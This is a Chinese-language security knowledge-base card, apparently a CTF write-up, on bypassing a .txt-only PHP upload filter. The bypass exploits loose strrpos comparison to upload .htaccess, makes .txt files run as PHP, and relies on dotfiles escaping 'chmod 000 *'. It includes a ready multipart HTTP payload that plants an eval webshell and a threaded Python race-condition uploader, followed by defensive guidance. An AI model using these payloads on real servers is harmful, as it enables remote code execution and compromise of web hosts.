---
id: web-generic-file-upload-htaccess-dotfile-chmod-glob-php-exec
title: 仅允许 .txt 上传 + 上传后 chmod 000 *：借 strrpos 松比较上传 .htaccess，用 auto_prepend_file/AddType 让 .txt 解析 PHP，且通配符不匹配点文件使 .htaccess/.shell.txt 逃过 chmod
type: scenario
domain: web
path: web/generic/file-upload
technique: htaccess-dotfile-chmod-glob-bypass-php-exec
tags:
- web
- php
- file-upload
- htaccess
- apache
- chmod
- glob
- dotfile
- webshell
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1038
  verified_at: '2026-12-10T10:34:36+08:00'
  notes: 已对照原文与全部19图核对；strrpos返回0与false松比较放行.htaccess、auto_prepend_file/AddType让.txt解析PHP、chmod -- 000 *不匹配点文件（图17 ls -al实证）、条件竞争脚本与读flag需cd ../../均与原文一致；Dockerfile中get_flag为4755与flag.txt 400权限一致
url: /docs/web/generic/file-upload/web-generic-file-upload-htaccess-dotfile-chmod-glob-php-exec/
draft: false
kb_aliases:
- Art Contest 上传
- chmod 000 * 点文件绕过
- .htaccess 无点判断绕过
- auto_prepend_file .shell.txt
- AddType txt php
- shell 通配符不匹配 dotfile
- Art Contest
---

## 一句话结论

某 PHP 上传点只允许 `.txt` 扩展名、上传后执行 `shell_exec('chmod -- 000 *')` 禁止读取：但 `.htaccess` 因 `strrpos($name,'.')` 返回 0 被 `== false` 松比较当成"无扩展名"而放行；上传内容为 `php_value auto_prepend_file ".shell.txt"` + `AddType application/x-httpd-php .txt` 的 `.htaccess` 后，再上传 PHP 代码的 `.shell.txt`，两者都以点开头不被 shell 通配符 `*` 匹配而逃过 chmod，访问 .txt 即触发 auto_prepend 以 PHP 执行 webshell；非点文件场景还可利用"上传后 chmod"的时间窗做条件竞争。

## 原理

- **扩展名校验的点位置缺陷**：代码 `$lastDotPosition = strrpos($target_file, '.'); if ($lastDotPosition == false) { $extension = ''; } else { $extension = substr($target_file, $lastDotPosition + 1); }`。对文件名 `.htaccess`，`strrpos` 返回 0（位置 0 的点的下标），而 PHP 中 `0 == false` 为 true（松比较），于是走"无扩展名"分支，`$extension=''`，通过了 `if ($extension !== '' && $extension !== 'txt')` 的检查；随后 `move_uploaded_file(..., $target_dir . basename($_FILES['name']))` 仍用原始文件名，落盘为 `.htaccess`。
- **.htaccess 改写解析**：上传的 `.htaccess` 写入 `php_value auto_prepend_file ".shell.txt"` 与 `AddType application/x-httpd-php .txt`——Apache 在请求该目录下 PHP 时自动 prepend `.shell.txt`，并把 `.txt` 交给 PHP 解析；因此纯 `.txt` 文件即可承载/触发 PHP 代码。原题环境 Apache 2.4.62（无版本漏洞）且允许 `.htaccess` 生效（AllowOverride）。
- **chmod 000 的 glob 盲区**：上传完每次执行 `chmod -- 000 *`；shell 通配符 `*` 默认不匹配以 `.` 开头的文件，因此 `.htaccess` 与 `.shell.txt` 不会被改为 000，仍可被 Apache 读取/执行；其余普通上传文件被禁读。
- **触发链**：请求任意 `.txt`（或直接请求 `.shell.txt`）→ Apache 加载 `.htaccess` → auto_prepend 执行 `.shell.txt` 中的 PHP（`<?php eval($_POST[1]);?>` 或 `system(...)`）→ webshell。
- **条件竞争变体**：chmod 在每次上传成功后执行，若只能用非点文件名，可多线程持续上传 shell 并高频请求，命中"上传完成到 chmod 生效"之间的窗口（原文脚本用随机文件名上传+轮询读取）。

## 触发条件

- PHP + Apache，上传目录位于 Web 根下且允许 `.htaccess`（AllowOverride All/FileInfo），`mod_php` 可用。
- 上传代码存在"文件名/扩展名判定"缺陷（本例 `strrpos == false` 松比较）且最终用原始文件名落盘。
- 上传后通过 shell 通配符（`chmod 000 *`）限制读取；目录内无其它更严格的访问控制（如 Web 服务器层面拒绝 dotfile）。
- 非点文件利用需要条件竞争窗口；点文件链只需 `.htaccess` 与点前缀 shell 均可上传。

## 利用步骤

1. 正常上传观察限制：仅 `.txt`、大小限制、上传后文件不可读（chmod 000）。
2. 上传 `.htaccess`：`php_value auto_prepend_file ".shell.txt"`、`AddType application/x-httpd-php .txt`（及任意注释行伪装图片头）。filename 用 `.htaccess`，绕扩展名校验。
3. 上传 PHP 代码到 `.shell.txt`（或 `shell.php.txt` 配合 auto_prepend 指向它）；内容如 `<?php eval($_POST[1]);?>`。
4. 访问上传目录下触发路径（任意 `.txt` 或被 prepend 的 PHP 请求），用蚁剑/curl 带 POST 执行命令。
5. 读 flag：如 `system('cd ../../;./get_flag')`（flag 程序需在正确工作目录执行）。
6. 若 `.htaccess`/点文件被拦，改用条件竞争：多线程持续上传 `a.txt` shell 并循环 GET 随机文件名，命中最短窗口。

## PoC

```http
POST / HTTP/1.1
Content-Type: multipart/form-data; boundary=----B

------B
Content-Disposition: form-data; name="fileToUpload"; filename=".htaccess"
Content-Type: text/plain

#define width 1337
php_value auto_prepend_file ".shell.txt"
AddType application/x-httpd-php .txt
------B
Content-Disposition: form-data; name="fileToUpload"; filename=".shell.txt"
Content-Type: text/plain

<?php eval($_POST[1]);?>
------B--
```

```python
# 条件竞争变体（非点文件名）：持续上传 + 轮询读取
import hashlib, random, threading, requests
url = "http://target/"
sess = requests.session()
sessionId = hashlib.md5(str(random.randint(100000,999999)).encode()).hexdigest()
def upload_shell():
    while True:
        fn = hashlib.md5(str(random.randint(100000,999999)).encode()).hexdigest()
        sess.post(url, files={"fileToUpload": (f"{fn}.txt", "<?php system('id');?>")},
                  cookies={"PHPSESSID": sessionId})
def get_shell():
    while True:
        fn = hashlib.md5(str(random.randint(100000,999999)).encode()).hexdigest()
        r = sess.get(url + f"uploads/{sessionId}/{fn}.txt", cookies={"PHPSESSID": sessionId})
        if r.status_code < 400: print(r.text)
threading.Thread(target=upload_shell).start(); get_shell()
```

## 变体与关联

- 与 [[web-generic-file-upload-htaccess-handler-override]]、[[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]、[[web-generic-file-upload-ai-first-1kb-scan-padding-htaccess-webshell]] 对比：同为上传 `.htaccess` 改写解析；本卡差异是"无点文件名判断的松比较漏洞"与"chmod 000 * 不匹配点文件"两层组合，另有非点文件条件竞争变体。
- 与 [[web-generic-file-upload-dotless-filename-extension-waf-bypass]] 对比：同属文件名点位置/无扩展名逻辑缺陷；本卡利用点是 `strrpos` 返回 0 与 false 的松比较，落盘名即 `.htaccess`。
- 关联：`auto_prepend_file`/`AddType` 属 Apache 配置型执行；`chmod` glob 盲区也适用于其它"清理脚本"（如 `rm *`、`chmod *`）——点文件/隐藏文件同样逃逸。
- 边界：Aliyun/其它托管环境可能禁用 .htaccess 或 dotfile 访问；Apache 需 AllowOverride；PHP-FPM 下 php_value 可能不生效（需 php_admin_value 或 .user.ini）时改用 .user.ini。

## 检测与防御

- 上传校验：用 `pathinfo($name, PATHINFO_EXTENSION)` + 严格 `in_array`，拒绝空扩展名与以点开头的文件名；落盘名由服务端生成（随机+固定扩展名），不使用原始文件名；禁止 `.htaccess`/`.user.ini` 等配置文件名。
- 服务器：上传目录 `AllowOverride None`、禁用 PHP 在该目录执行（`php_admin_flag engine off` 或 RemoveHandler），或将上传存储移出 Web 根并做下载代理。
- 清理：清理/权限脚本使用 `find . -maxdepth 1 -name '.*' -o ...` 或 `chmod -- 000 .* *`，覆盖点文件；不要用裸 `*`。
- 检测：监控 Web 目录新增/修改 `.htaccess`、`.user.ini`、点前缀脚本；上传接口对 filename 含点开头/无扩展名请求告警；webshell 查杀与访问日志中 `.txt` 返回 PHP 输出的异常组合。
